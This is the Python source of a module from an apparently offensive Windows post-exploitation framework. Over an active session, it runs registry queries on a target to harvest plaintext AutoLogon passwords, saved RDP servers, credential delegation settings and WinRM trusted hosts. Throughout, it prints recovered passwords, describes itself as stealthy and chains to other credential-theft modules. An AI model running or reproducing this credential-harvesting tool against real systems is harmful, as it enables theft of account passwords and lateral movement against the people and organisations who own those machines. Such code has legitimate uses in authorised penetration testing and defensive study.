"""
winxploit.modules.credential.registry.autologon - Winlogon AutoLogon Credentials
==================================================================================

Extracts Windows AutoLogon credentials stored in the Winlogon registry
key and related locations.

**Mechanism**: Windows supports automatic logon via registry values
under ``HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon``.
When AutoAdminLogon is enabled, the following values store the
credentials used for automatic logon:

  - ``DefaultUserName``    -- The account username
  - ``DefaultPassword``    -- The account password (plaintext!)
  - ``DefaultDomainName``  -- The domain or computer name
  - ``AutoAdminLogon``     -- Enable flag (``"1"`` = enabled)

Additionally, credentials may be stored in:
  - ``AltDefaultUserName`` / ``AltDefaultPassword`` (alternate logon)
  - ``HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\
    AutoLogonSID`` (SID-based auto-logon)
  - LSA secrets (``DefaultPassword`` stored as LSA secret on some versions)

These values are readable by any local user (non-admin) for
DefaultUserName and DefaultDomainName, though DefaultPassword
typically requires elevated privileges to read from the registry.

Affected OS: All Windows versions (Desktop & Server).

MITRE ATT&CK: T1552.002 (Unsecured Credentials: Credentials in Registry)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import get_reg_dword, get_reg_value, parse_reg_query, sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Registry locations for autologon credentials
# ---------------------------------------------------------------------------

_WINLOGON_KEY = (
    r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
)

_WINLOGON_VALUES = [
    "DefaultUserName",
    "DefaultPassword",
    "DefaultDomainName",
    "AutoAdminLogon",
    "AltDefaultUserName",
    "AltDefaultPassword",
    "AltDefaultDomainName",
    "AutoLogonSID",
    "ForceAutoLogon",
    "AutoLogonCount",
    "LastUsedUsername",
]

# Additional registry locations that may contain autologon-related info
_ADDITIONAL_KEYS: list[tuple[str, str, list[str]]] = [
    (
        "RunAs cache",
        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU",
        [],  # All values
    ),
    (
        "Credential Delegation",
        r"HKLM\SOFTWARE\Policies\Microsoft\Windows\CredentialsDelegation",
        [
            "AllowDefaultCredentials",
            "ConcatenateDefaults_AllowDefault",
            "AllowDefCredentialsWhenNTLMOnly",
        ],
    ),
    (
        "WinRM Trusted Hosts",
        r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\WSMAN\Client",
        ["TrustedHosts"],
    ),
    (
        "Remote Desktop Servers",
        r"HKCU\Software\Microsoft\Terminal Server Client\Servers",
        [],  # Enumerate subkeys
    ),
]


class AutologonModule(BaseModule):
    """Extract Windows AutoLogon credentials from the Winlogon registry key.

    Reads the ``HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\
    Winlogon`` registry key to extract:

    1. **Default credentials** -- ``DefaultUserName``, ``DefaultPassword``,
       and ``DefaultDomainName`` used for automatic logon.
    2. **Alternate credentials** -- ``AltDefaultUserName`` and
       ``AltDefaultPassword`` for alternate logon configurations.
    3. **AutoLogon state** -- ``AutoAdminLogon`` flag, ``ForceAutoLogon``,
       and ``AutoLogonCount``.

    Additionally checks for RDP saved credentials and credential
    delegation settings that may expose stored credentials.

    This is a stealth-level module -- registry reads generate minimal
    logging and are indistinguishable from normal system activity.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/registry/autologon"
    description = (
        "Extract Windows AutoLogon credentials (DefaultPassword, "
        "DefaultUserName) from the Winlogon registry key"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1552/002/",
        "https://docs.microsoft.com/en-us/troubleshoot/windows-server/"
        "user-profiles-and-logon/turn-on-automatic-logon",
        "https://pentestlab.blog/2017/04/19/stored-credentials/",
    ]
    mitre_attack = ["T1552.002"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.STEALTH
    opsec_artifacts = [
        "Registry read operations (extremely low noise)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="CHECK_RDP",
            description="Also check for saved RDP credentials",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="CHECK_DELEGATION",
            description="Check credential delegation policies",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if AutoLogon is configured on the target.

        Reads the ``AutoAdminLogon`` value to determine if automatic
        logon is enabled.
        """
        try:
            stdout, _, rc = await self._exec(
                session,
                f'reg query "{_WINLOGON_KEY}" /v AutoAdminLogon 2>nul',
            )

            if rc == 0 and stdout:
                auto_logon_val = get_reg_value(stdout, "AutoAdminLogon")
                if auto_logon_val and auto_logon_val.strip() == "1":
                    # Check if DefaultPassword exists
                    stdout_pw, _, _ = await self._exec(
                        session,
                        f'reg query "{_WINLOGON_KEY}" '
                        f'/v DefaultPassword 2>nul',
                    )
                    has_password = (
                        stdout_pw and "DefaultPassword" in stdout_pw
                        and "REG_SZ" in stdout_pw
                    )

                    if has_password:
                        return CheckResult.likely_vulnerable(
                            confidence=0.95,
                            details=(
                                "AutoAdminLogon is ENABLED and "
                                "DefaultPassword is set. Plaintext "
                                "credentials are available."
                            ),
                        )

                    return CheckResult.likely_vulnerable(
                        confidence=0.60,
                        details=(
                            "AutoAdminLogon is ENABLED but "
                            "DefaultPassword may be stored in LSA "
                            "secrets rather than the registry."
                        ),
                    )

                return CheckResult.not_vulnerable(
                    details="AutoAdminLogon is not enabled (value != 1)",
                )

            # Check if there's a DefaultUserName even without AutoAdminLogon
            stdout_user, _, _ = await self._exec(
                session,
                f'reg query "{_WINLOGON_KEY}" /v DefaultUserName 2>nul',
            )
            if stdout_user and "DefaultUserName" in stdout_user:
                return CheckResult.likely_vulnerable(
                    confidence=0.40,
                    details=(
                        "DefaultUserName is set but AutoAdminLogon "
                        "is not explicitly enabled. May have been "
                        "disabled but credentials remain."
                    ),
                )

            return CheckResult.not_vulnerable(
                details="No AutoLogon configuration found",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Extract AutoLogon credentials and related registry data.

        Workflow:
            1. Read all Winlogon autologon values.
            2. Check for alternate autologon credentials.
            3. Optionally check RDP saved connections.
            4. Optionally check credential delegation policies.
            5. Report findings.

        Returns:
            ModuleResult with extracted credentials.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {}

        output_lines.append("[*] AutoLogon Credential Extraction - Starting")
        output_lines.append(f"[*] Target: {session.host}")

        try:
            # Step 1: Read Winlogon values
            output_lines.append(
                f"\n[*] Querying: {_WINLOGON_KEY}"
            )
            winlogon_data = await self._read_winlogon(session, output_lines)
            structured["winlogon"] = winlogon_data

            # Extract primary AutoLogon credentials
            default_user = winlogon_data.get("DefaultUserName", "")
            default_pass = winlogon_data.get("DefaultPassword", "")
            default_domain = winlogon_data.get("DefaultDomainName", ".")
            auto_logon = winlogon_data.get("AutoAdminLogon", "0")

            output_lines.append(f"    AutoAdminLogon:   {auto_logon}")
            output_lines.append(f"    DefaultUserName:  {default_user or '(not set)'}")
            output_lines.append(f"    DefaultDomainName:{default_domain or '(not set)'}")

            if default_pass:
                output_lines.append(
                    f"    DefaultPassword:  {default_pass}"
                )
                output_lines.append("    [+] PLAINTEXT PASSWORD FOUND!")
                credentials.append(
                    CredentialInfo(
                        cred_type="plaintext",
                        domain=default_domain or ".",
                        username=default_user,
                        value=default_pass,
                        source="Winlogon AutoLogon (DefaultPassword)",
                    )
                )
            else:
                output_lines.append(
                    "    DefaultPassword:  (not set or in LSA secrets)"
                )

            # Step 2: Check alternate credentials
            alt_user = winlogon_data.get("AltDefaultUserName", "")
            alt_pass = winlogon_data.get("AltDefaultPassword", "")
            alt_domain = winlogon_data.get("AltDefaultDomainName", "")

            if alt_user or alt_pass:
                output_lines.append("\n[*] Alternate AutoLogon:")
                output_lines.append(
                    f"    AltDefaultUserName:  {alt_user or '(not set)'}"
                )
                output_lines.append(
                    f"    AltDefaultDomainName:{alt_domain or '(not set)'}"
                )
                if alt_pass:
                    output_lines.append(
                        f"    AltDefaultPassword:  {alt_pass}"
                    )
                    output_lines.append(
                        "    [+] ALTERNATE PLAINTEXT PASSWORD FOUND!"
                    )
                    credentials.append(
                        CredentialInfo(
                            cred_type="plaintext",
                            domain=alt_domain or ".",
                            username=alt_user,
                            value=alt_pass,
                            source="Winlogon AutoLogon (AltDefaultPassword)",
                        )
                    )

            # Additional winlogon info
            force_auto = winlogon_data.get("ForceAutoLogon", "")
            logon_count = winlogon_data.get("AutoLogonCount", "")
            last_user = winlogon_data.get("LastUsedUsername", "")

            if force_auto:
                output_lines.append(f"\n    ForceAutoLogon:   {force_auto}")
            if logon_count:
                output_lines.append(f"    AutoLogonCount:   {logon_count}")
            if last_user:
                output_lines.append(f"    LastUsedUsername:  {last_user}")

            # Step 3: Check RDP saved connections
            if self.get_option("CHECK_RDP"):
                output_lines.append(
                    "\n[*] Checking saved RDP connections..."
                )
                rdp_data = await self._check_rdp_connections(
                    session, output_lines,
                )
                structured["rdp_connections"] = rdp_data

            # Step 4: Check credential delegation
            if self.get_option("CHECK_DELEGATION"):
                output_lines.append(
                    "\n[*] Checking credential delegation policies..."
                )
                delegation_data = await self._check_credential_delegation(
                    session, output_lines,
                )
                structured["credential_delegation"] = delegation_data

            # Step 5: Check WinRM trusted hosts
            output_lines.append("\n[*] Checking WinRM configuration...")
            winrm_data = await self._check_winrm(session, output_lines)
            structured["winrm"] = winrm_data

            # Summary
            output_lines.append("")
            output_lines.append("=" * 55)
            output_lines.append("  AUTOLOGON CREDENTIAL RESULTS")
            output_lines.append("=" * 55)
            output_lines.append(
                f"  AutoLogon enabled:     "
                f"{'Yes' if auto_logon == '1' else 'No'}"
            )
            output_lines.append(
                f"  Credentials found:     {len(credentials)}"
            )
            output_lines.append("=" * 55)

            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured,
                credentials_found=credentials,
                mitre_techniques_used=["T1552.002"],
                next_recommended=[
                    "credential/registry/putty",
                    "credential/registry/vnc",
                    "credential/file/unattend",
                ],
                start_time=start_time,
                end_time=end_time,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"AutoLogon extraction failed: {exc}",
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """No cleanup needed -- this module only reads registry values."""
        return True

    # ======================================================================
    # Registry reading
    # ======================================================================

    async def _read_winlogon(
        self,
        session: Any,
        output_lines: list[str],
    ) -> dict[str, str]:
        """Read all relevant values from the Winlogon registry key.

        Uses ``get_reg_value`` from ``winxploit.utils.locale`` for
        locale-safe registry output parsing.

        Returns:
            Dictionary mapping value names to their data.
        """
        data: dict[str, str] = {}

        for value_name in _WINLOGON_VALUES:
            try:
                safe_name = sanitize_command_arg(value_name)
            except ValueError:
                logger.warning("Skipping unsafe registry value name: %r", value_name)
                continue
            stdout, _, rc = await self._exec(
                session,
                f'reg query "{_WINLOGON_KEY}" /v {safe_name} 2>nul',
            )
            if rc == 0 and stdout:
                val = get_reg_value(stdout, value_name)
                if val is not None:
                    data[value_name] = val

        return data

    async def _check_rdp_connections(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Check for saved RDP connection credentials.

        Reads ``HKCU\\Software\\Microsoft\\Terminal Server Client\\Servers``
        for saved RDP connection information including usernames.

        Returns:
            List of RDP connection info dictionaries.
        """
        connections: list[dict[str, str]] = []

        rdp_key = (
            r"HKCU\Software\Microsoft\Terminal Server Client\Servers"
        )
        stdout, _, rc = await self._exec(
            session, f'reg query "{rdp_key}" /s 2>nul',
        )
        if rc != 0 or not stdout:
            output_lines.append("    [-] No saved RDP connections found")
            return connections

        current_server = ""
        current_hint = ""

        for line in stdout.splitlines():
            line = line.strip()
            if not line:
                continue

            if line.startswith("HKEY_"):
                # Save previous entry
                if current_server:
                    connections.append({
                        "server": current_server,
                        "username_hint": current_hint,
                    })

                # Extract server name from key path
                parts = line.rsplit("\\", 1)
                current_server = parts[-1] if len(parts) > 1 else ""
                current_hint = ""

            elif "UsernameHint" in line:
                hint_val = get_reg_value(line, "UsernameHint")
                if hint_val is not None:
                    current_hint = hint_val

        # Don't forget the last entry
        if current_server:
            connections.append({
                "server": current_server,
                "username_hint": current_hint,
            })

        if connections:
            output_lines.append(
                f"    [+] Found {len(connections)} saved RDP connection(s):"
            )
            for conn in connections:
                output_lines.append(
                    f"        {conn['server']} "
                    f"(user: {conn['username_hint'] or 'unknown'})"
                )
        else:
            output_lines.append("    [-] No saved RDP connections found")

        return connections

    async def _check_credential_delegation(
        self,
        session: Any,
        output_lines: list[str],
    ) -> dict[str, Any]:
        """Check credential delegation group policy settings.

        Checks for CredSSP delegation policies that may allow credential
        forwarding to specific servers.

        Returns:
            Dictionary with delegation configuration.
        """
        delegation: dict[str, Any] = {}

        deleg_key = (
            r"HKLM\SOFTWARE\Policies\Microsoft\Windows\CredentialsDelegation"
        )
        stdout, _, rc = await self._exec(
            session, f'reg query "{deleg_key}" /s 2>nul',
        )

        if rc != 0 or not stdout:
            output_lines.append(
                "    [-] No credential delegation policies configured"
            )
            return delegation

        # Parse delegation settings using locale-safe helpers
        allow_default = False
        allow_ntlm = False
        targets: list[str] = []

        allow_default_val = get_reg_dword(stdout, "AllowDefaultCredentials")
        if allow_default_val is not None:
            allow_default = allow_default_val == 1

        allow_ntlm_val = get_reg_dword(stdout, "AllowDefCredentialsWhenNTLMOnly")
        if allow_ntlm_val is not None:
            allow_ntlm = allow_ntlm_val == 1

        # Server targets (numbered values like "1", "2", etc.)
        for rv in parse_reg_query(stdout):
            if rv.name.isdigit() and rv.type == "REG_SZ" and rv.data:
                targets.append(rv.data)

        delegation["allow_default_credentials"] = allow_default
        delegation["allow_ntlm_only"] = allow_ntlm
        delegation["targets"] = targets

        if allow_default or allow_ntlm:
            output_lines.append(
                "    [+] Credential delegation is ENABLED"
            )
            if targets:
                output_lines.append(
                    f"        Delegation targets: {', '.join(targets)}"
                )
            if allow_ntlm:
                output_lines.append(
                    "        [!] NTLM-only delegation is allowed"
                )
        else:
            output_lines.append(
                "    [-] Credential delegation is not enabled"
            )

        return delegation

    async def _check_winrm(
        self,
        session: Any,
        output_lines: list[str],
    ) -> dict[str, Any]:
        """Check WinRM trusted hosts configuration.

        Returns:
            Dictionary with WinRM configuration data.
        """
        winrm_data: dict[str, Any] = {}

        winrm_key = (
            r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\WSMAN\Client"
        )
        stdout, _, rc = await self._exec(
            session, f'reg query "{winrm_key}" /v TrustedHosts 2>nul',
        )
        if rc == 0 and stdout:
            trusted_val = get_reg_value(stdout, "TrustedHosts")
            if trusted_val is not None:
                trusted = trusted_val.strip()
                winrm_data["trusted_hosts"] = trusted
                if trusted and trusted != "(value not set)":
                    output_lines.append(
                        f"    [+] WinRM TrustedHosts: {trusted}"
                    )
                    if trusted == "*":
                        output_lines.append(
                            "        [!] TrustedHosts is set to '*' "
                            "(all hosts trusted)"
                        )
                else:
                    output_lines.append(
                        "    [-] WinRM TrustedHosts not configured"
                    )
        else:
            output_lines.append(
                "    [-] WinRM configuration not accessible"
            )

        return winrm_data

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
